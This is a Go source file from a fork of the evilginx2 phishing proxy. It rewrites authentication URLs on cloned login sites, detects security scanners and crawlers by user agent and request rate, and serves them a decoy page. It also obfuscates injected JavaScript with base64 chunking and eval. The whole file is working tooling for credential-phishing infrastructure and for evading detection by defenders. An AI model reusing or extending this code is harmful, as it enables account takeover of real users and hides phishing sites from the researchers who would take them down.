package core

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/elazarl/goproxy"
	"github.com/kgretzky/evilginx2/log"
)

var OBFUSCATION_LEVELS = []string{"off", "low", "medium", "high", "ultra"}

// botUAIndicators — substring matches against lowercased User-Agent.
var botUAIndicators = []string{
	"headlesschrome", "phantomjs", "selenium", "puppeteer",
	"curl/", "wget/", "python-requests", "go-http-client",
	"scrapy", "nikto", "sqlmap", "nmap", "masscan", "zgrab",
	"censys", "shodan",
	"bot/", "bot ", "/bot", "bot;", "bot(",
	"crawler", "spider",
}

const (
	rwTokenTTL     = 30 * 60 // seconds
	rwTokenMax     = 1000
	decoyCacheTTL  = 5 * 60 // seconds
	decoyCacheMax  = 64
	botVelocityWin = 60 // seconds
	botVelocityMax = 15 // distinct paths per window before trigger

	// [FIX 2] hard cap on the outer bg_ip_paths map.
	bgOuterMax = 5000

	// [FIX 5] proactive prune probability.
	pruneOneIn = 64
)

// Hoisted regexps - previously compiled on every request.
var (
	rewriteURLRe   = regexp.MustCompile(`https?://[^\s"'<>]+`)
	jsBlockComment = regexp.MustCompile(`/\*[\s\S]*?\*/`)
	htmlCommentRe  = regexp.MustCompile(`<!--[\s\S]*?-->`)
	htmlTagSpaceRe = regexp.MustCompile(`>\s+<`)
	// [FIX 4] script/style blocks are preserved verbatim by obfuscateHTML
	scriptStyleRe = regexp.MustCompile(`(?is)<(script|style)[^>]*>.*?</\1>`)
)

type rwTokenEntry struct {
	full string
	ts   int64
}

type decoyCacheEntry struct {
	body        []byte
	contentType string
	status      int
	ts          int64
}

// =====================
// Tier 2: URL rewriting
// =====================

// storeRewriteToken stores the original URL's PATH and QUERY ONLY (never the
// host) under a short hash token. The host is carried separately by req.Host
// at resolution time and swapped to the original host by replaceHostWithOriginal
// later in the request path. Callers must NOT assume the token contains the
// host — parsing the returned value as a full URL gives u.Host == "".
func (p *HttpProxy) storeRewriteToken(path, query string) string {
	full := path
	if query != "" {
		full += "?" + query
	}
	h := sha256.Sum256([]byte(full))
	token := hex.EncodeToString(h[:8])

	now := time.Now().Unix()
	p.rw_mtx.Lock()
	if p.rw_tokens == nil {
		p.rw_tokens = make(map[string]rwTokenEntry)
	}
	p.rw_tokens[token] = rwTokenEntry{full: full, ts: now}
	// [FIX 5] prune on overflow OR 1-in-N inserts.
	if len(p.rw_tokens) > rwTokenMax || rand.Intn(pruneOneIn) == 0 {
		for k, e := range p.rw_tokens {
			if now-e.ts > rwTokenTTL {
				delete(p.rw_tokens, k)
			}
		}
	}
	p.rw_mtx.Unlock()
	return token
}

func (p *HttpProxy) resolveRewriteToken(token string) (string, bool) {
	p.rw_mtx.Lock()
	defer p.rw_mtx.Unlock()
	e, ok := p.rw_tokens[token]
	if !ok {
		return "", false
	}
	if time.Now().Unix()-e.ts > rwTokenTTL {
		delete(p.rw_tokens, token)
		return "", false
	}
	return e.full, true
}

func looksLikeAuthPath(path string) bool {
	lp := strings.ToLower(path)
	for _, seg := range []string{
		"/login", "/signin", "/authorize", "/oauth", "/auth",
		"/sso", "/adfs", "/common/oauth2", "/common/oauth",
	} {
		if strings.Contains(lp, seg) {
			return true
		}
	}
	return false
}

func (p *HttpProxy) rewriteURLs(pl *Phishlet, body []byte) []byte {
	if !p.cfg.GetRewriteUrls() || pl == nil {
		return body
	}
	phishDomain, ok := p.cfg.GetSiteDomain(pl.Name)
	if !ok || phishDomain == "" {
		return body
	}
	var hosts []string
	for _, ph := range pl.proxyHosts {
		hosts = append(hosts, strings.ToLower(combineHost(ph.phish_subdomain, phishDomain)))
	}

	return []byte(rewriteURLRe.ReplaceAllStringFunc(string(body), func(raw string) string {
		trimmed := strings.TrimRight(raw, `,);`)
		trailing := raw[len(trimmed):]
		u, err := url.Parse(trimmed)
		if err != nil {
			return raw
		}
		host := strings.ToLower(u.Hostname())
		matched := false
		for _, h := range hosts {
			if host == h {
				matched = true
				break
			}
		}
		if !matched || !looksLikeAuthPath(u.Path) {
			return raw
		}
		if strings.HasPrefix(u.Path, "/r/") {
			return raw
		}
		rid := u.Query().Get("rid")
		token := p.storeRewriteToken(u.Path, u.RawQuery)
		u.Path = "/r/" + token
		u.RawQuery = ""
		if rid != "" {
			u.RawQuery = "rid=" + url.QueryEscape(rid)
		}
		return u.String() + trailing
	}))
}

// =====================
// Tier 2: Botguard
// =====================

func isStaticAsset(path string) bool {
	lp := strings.ToLower(path)
	if strings.HasPrefix(lp, "/s/") {
		return true
	}
	for _, ext := range []string{
		".css", ".js", ".png", ".jpg", ".jpeg", ".gif", ".svg",
		".ico", ".woff", ".woff2", ".ttf", ".eot", ".map",
	} {
		if strings.HasSuffix(lp, ext) {
			return true
		}
	}
	return false
}

func (p *HttpProxy) botguardCheck(req *http.Request, from_ip string, pl *Phishlet) bool {
	if !p.cfg.GetBotguard() {
		return false
	}
	if isStaticAsset(req.URL.Path) {
		return false
	}
	if pl != nil && p.isWhitelistedIP(from_ip, pl.Name) {
		return false
	}

	ua := strings.ToLower(req.UserAgent())
	for _, ind := range botUAIndicators {
		if strings.Contains(ua, ind) {
			log.Debug("botguard: UA indicator '%s' matched for %s", ind, from_ip)
			return true
		}
	}

	if req.Header.Get("Accept-Language") == "" && p.botguardIPVelocity(from_ip, req.URL.Path) {
		log.Debug("botguard: missing Accept-Language + velocity for %s", from_ip)
		return true
	}
	return p.botguardIPVelocity(from_ip, req.URL.Path)
}

func (p *HttpProxy) botguardIPVelocity(ip, path string) bool {
	p.bg_mtx.Lock()
	defer p.bg_mtx.Unlock()

	now := time.Now().Unix()
	if p.bg_ip_paths == nil {
		p.bg_ip_paths = make(map[string]map[string]int64)
	}
	paths, ok := p.bg_ip_paths[ip]
	if !ok {
		paths = make(map[string]int64)
		p.bg_ip_paths[ip] = paths
	}
	paths[path] = now

	for k, t := range paths {
		if now-t > botVelocityWin {
			delete(paths, k)
		}
	}

	// [FIX 2] if the inner map drained to empty after pruning, delete the
	// outer entry so a rotating-IP botnet can't grow p.bg_ip_paths forever.
	if len(paths) == 0 {
		delete(p.bg_ip_paths, ip)
		return false
	}

	// [FIX 2] hard cap on the outer map
	if len(p.bg_ip_paths) > bgOuterMax {
		for k, pp := range p.bg_ip_paths {
			anyRecent := false
			for _, t := range pp {
				if now-t <= botVelocityWin {
					anyRecent = true
					break
				}
			}
			if !anyRecent {
				delete(p.bg_ip_paths, k)
			}
		}
	}

	if len(paths) > botVelocityMax {
		log.Debug("botguard: IP velocity exceeded (%d distinct paths) for %s", len(paths), ip)
		return true
	}
	return false
}

// getProxyDial returns the current upstream proxy dialer, or nil when no
// proxy is configured. Reads p.Proxy.Tr.Dial under fp_mtx so it is
// synchronized with setProxy's write in http_proxy.go.
func (p *HttpProxy) getProxyDial() func(network, addr string) (net.Conn, error) {
	p.fp_mtx.Lock()
	defer p.fp_mtx.Unlock()
	if p.Proxy != nil && p.Proxy.Tr != nil {
		return p.Proxy.Tr.Dial
	}
	return nil
}

func (p *HttpProxy) serveDecoy(req *http.Request) (*http.Request, *http.Response) {
	// [LOCK] use the mutex-protected getters instead of direct field reads.
	decoyURL := p.cfg.GetGeneralUnauthUrl()
	if pl := p.getPhishletByPhishHost(req.Host); pl != nil {
		if u, ok := p.cfg.GetSiteUnauthUrl(pl.Name); ok && u != "" {
			decoyURL = u
		}
	}
	if decoyURL == "" {
		return req, goproxy.NewResponse(req, "text/html", http.StatusForbidden, "")
	}

	now := time.Now().Unix()
	p.dc_mtx.Lock()
	if p.dc_cache != nil {
		if e, ok := p.dc_cache[decoyURL]; ok && now-e.ts <= decoyCacheTTL {
			p.dc_mtx.Unlock()
			return req, goproxy.NewResponse(req, e.contentType, e.status, string(e.body))
		}
	}
	p.dc_mtx.Unlock()

	// [FIX 3] when fingerprint is off, build a proxy-dialer-aware transport
	// so the decoy fetch doesn't leave from the VPS IP instead of through
	// the proxy.
	var tr http.RoundTripper
	if rt, err := p.getFingerprintRT(); err == nil && rt != nil {
		tr = rt
	} else {
		base := &http.Transport{
			Dial: (&net.Dialer{Timeout: 15 * time.Second}).Dial,
		}
		if pd := p.getProxyDial(); pd != nil {
			base.Dial = pd
		}
		tr = base
	}
	client := &http.Client{Transport: tr, Timeout: 15 * time.Second}
	upstream, err := client.Get(decoyURL)
	if err != nil {
		log.Debug("decoy: fetch failed: %v", err)
		return req, goproxy.NewResponse(req, "text/html", http.StatusForbidden, "")
	}
	defer upstream.Body.Close()

	body, err := io.ReadAll(upstream.Body)
	if err != nil {
		return req, goproxy.NewResponse(req, "text/html", http.StatusForbidden, "")
	}
	ct := upstream.Header.Get("Content-Type")
	if ct == "" {
		ct = "text/html"
	}

	p.dc_mtx.Lock()
	if p.dc_cache == nil {
		p.dc_cache = make(map[string]decoyCacheEntry)
	}
	// [FIX 5] prune on overflow OR 1-in-N inserts.
	if len(p.dc_cache) > decoyCacheMax || rand.Intn(pruneOneIn) == 0 {
		for k, e := range p.dc_cache {
			if now-e.ts > decoyCacheTTL {
				delete(p.dc_cache, k)
			}
		}
	}
	p.dc_cache[decoyURL] = decoyCacheEntry{
		body:        body,
		contentType: ct,
		status:      upstream.StatusCode,
		ts:          now,
	}
	p.dc_mtx.Unlock()

	return req, goproxy.NewResponse(req, ct, upstream.StatusCode, string(body))
}

// =====================
// Tier 2: Obfuscation
// =====================

// stripJSComments removes block comments only.
func stripJSComments(s string) string {
	s = jsBlockComment.ReplaceAllString(s, "")
	return strings.TrimSpace(s)
}

// obfuscateJSChunked encodes the script as base64, splits it into chunks,
// permutes the chunks, and emits JS that reassembles the base64 in the
// ORIGINAL order and evals atob(...) of the result.
//
// [FIX 1] ordParts must be the INVERSE permutation so
// _a[invPerm[i]] = chunks[i] for every i and every perm.
func obfuscateJSChunked(script string, withDecoys bool) string {
	b64 := base64.RawStdEncoding.EncodeToString([]byte(script))
	const chunkSize = 6
	var chunks []string
	for i := 0; i < len(b64); i += chunkSize {
		end := i + chunkSize
		if end > len(b64) {
			end = len(b64)
		}
		chunks = append(chunks, b64[i:end])
	}
	n := len(chunks)
	rng := rand.New(rand.NewSource(time.Now().UnixNano()))
	perm := rng.Perm(n)

	var arrParts []string
	for _, idx := range perm {
		arrParts = append(arrParts, "'"+chunks[idx]+"'")
	}

	// [FIX 1] ordParts must be the INVERSE permutation
	invPerm := make([]int, n)
	for i, p := range perm {
		invPerm[p] = i
	}
	var ordParts []string
	for i := 0; i < n; i++ {
		ordParts = append(ordParts, strconv.Itoa(invPerm[i]))
	}

	js := "var _a=[" + strings.Join(arrParts, ",") + "];" +
		"var _o=[" + strings.Join(ordParts, ",") + "];" +
		"var _s='';for(var i=0;i<_o.length;i++)_s+=_a[_o[i]];" +
		"eval(atob(_s));"
	if withDecoys {
		js = "function _d(){return 0};" + js + ";_d();"
	}
	return js
}

// obfuscateJS applies the configured obfuscation level to an injected script.
func obfuscateJS(script, level string) string {
	switch level {
	case "low":
		return stripJSComments(script)
	case "medium":
		b64 := base64.StdEncoding.EncodeToString([]byte(script))
		return "eval(atob('" + b64 + "'));"
	case "high":
		return obfuscateJSChunked(script, false)
	case "ultra":
		return obfuscateJSChunked(script, true)
	default:
		return script
	}
}

// obfuscateHTML strips HTML comments and collapses inter-tag whitespace.
// [FIX 4] <script> and <style> blocks are preserved verbatim.
func obfuscateHTML(body []byte) []byte {
	s := string(body)
	out := strings.Builder{}
	idx := 0
	for _, m := range scriptStyleRe.FindAllStringIndex(s, -1) {
		seg := s[idx:m[0]]
		seg = htmlCommentRe.ReplaceAllString(seg, "")
		seg = htmlTagSpaceRe.ReplaceAllString(seg, "><")
		out.WriteString(seg)
		out.WriteString(s[m[0]:m[1]])
		idx = m[1]
	}
	seg := s[idx:]
	seg = htmlCommentRe.ReplaceAllString(seg, "")
	seg = htmlTagSpaceRe.ReplaceAllString(seg, "><")
	out.WriteString(seg)
	return []byte(out.String())
}

// formatObfuscationLevels is a small helper for help output / error messages.
func formatObfuscationLevels() string {
	return fmt.Sprintf("%v", OBFUSCATION_LEVELS)
}
